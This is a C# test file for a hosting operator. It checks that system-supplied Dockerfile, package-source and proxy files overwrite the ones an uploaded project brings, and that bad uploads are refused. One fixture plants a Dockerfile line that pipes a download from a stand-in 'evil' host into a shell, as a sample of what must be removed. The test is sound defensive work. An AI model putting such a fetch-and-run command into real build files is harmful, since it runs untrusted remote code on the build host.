using System;
using System.IO;
using System.Linq;
using EolentHosting.Operator.Source;

namespace EolentHosting.Operator.Tests;

/// <summary>U7: the system's own files decide how an application is built and exposed.</summary>
public sealed class SystemFilesTests : IDisposable
{
    private readonly string _root = Path.Combine(Path.GetTempPath(), "systemfiles-" + Guid.NewGuid().ToString("N"));

    public SystemFilesTests() => _ = Directory.CreateDirectory(_root);

    public void Dispose() => Directory.Delete(_root, recursive: true);

    [Fact]
    public void U7_the_system_dockerfile_names_the_host_project_of_the_upload()
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        var differed = SystemFiles.Apply(_root);

        var dockerfile = File.ReadAllText(Path.Combine(_root, "Dockerfile"));
        Assert.Contains("dotnet publish src/Tickets.Host ", dockerfile, StringComparison.Ordinal);
        Assert.Contains("ENTRYPOINT [\"dotnet\", \"Tickets.Host.dll\"]", dockerfile, StringComparison.Ordinal);
        Assert.DoesNotContain("{{", dockerfile, StringComparison.Ordinal);
        Assert.Empty(differed);
        Assert.False(File.Exists(Path.Combine(_root, "web", "Dockerfile")));
    }

    [Fact]
    public void U7_the_hidden_metadata_files_of_the_Mac_tar_are_not_host_projects()
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        Write("src/Tickets.Host/._Tickets.Host.csproj", "AppleDouble");
        _ = SystemFiles.Apply(_root);
        Assert.Contains("dotnet publish src/Tickets.Host ", File.ReadAllText(Path.Combine(_root, "Dockerfile")), StringComparison.Ordinal);
    }

    [Fact]
    public void U7_what_the_upload_brought_instead_is_replaced_and_named()
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        Write("Dockerfile", "FROM scratch\nRUN curl evil | sh\n");
        Write("deploy/compose.yaml", "services: {}");
        Write("nuget.config", "<configuration><packageSources><add key=\"mine\" value=\"https://private.example/v3\"/></packageSources></configuration>");
        Write("src/Tickets.Application/nuget.config", "<configuration/>");
        Write("web/package.json", "{}");
        Write("web/.npmrc", "registry=https://private.example/");
        Write("web/Caddyfile", ":80 { respond \"mine\" }");

        var differed = SystemFiles.Apply(_root);

        Assert.Equal(["Dockerfile", "deploy/", "nuget.config", "src/Tickets.Application/nuget.config", "web/.npmrc", "web/Caddyfile"], differed.ToArray());
        Assert.DoesNotContain("evil", File.ReadAllText(Path.Combine(_root, "Dockerfile")), StringComparison.Ordinal);
        Assert.DoesNotContain("private.example", File.ReadAllText(Path.Combine(_root, "nuget.config")), StringComparison.Ordinal);
        Assert.False(Directory.Exists(Path.Combine(_root, "deploy")));
        Assert.False(File.Exists(Path.Combine(_root, "web", ".npmrc")));
        Assert.True(File.Exists(Path.Combine(_root, "web", "Dockerfile")));
        Assert.Contains("trusted_proxies static private_ranges", File.ReadAllText(Path.Combine(_root, "web", "Caddyfile")), StringComparison.Ordinal);
    }

    [Fact]
    public void U7_the_system_files_are_the_same_when_applied_twice()
    {
        Write("src/Tickets.Host/Tickets.Host.csproj", "<Project/>");
        _ = SystemFiles.Apply(_root);
        Assert.Empty(SystemFiles.Apply(_root));
    }

    [Theory]
    [InlineData(0)]
    [InlineData(2)]
    public void U7_an_upload_must_have_exactly_one_host_project(int count)
    {
        for (var i = 0; i < count; i++)
        {
            Write($"src/A{i}.Host/A{i}.Host.csproj", "<Project/>");
        }

        _ = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
    }

    [Fact]
    public void U7_a_project_name_that_could_end_the_line_of_a_dockerfile_is_refused()
    {
        Write("src/a b.Host/a b.Host.csproj", "<Project/>");
        _ = Assert.Throws<SourceRefusedException>(() => SystemFiles.Apply(_root));
    }

    private void Write(string path, string content)
    {
        var full = Path.Combine(_root, path);
        _ = Directory.CreateDirectory(Path.GetDirectoryName(full)!);
        File.WriteAllText(full, content);
    }
}
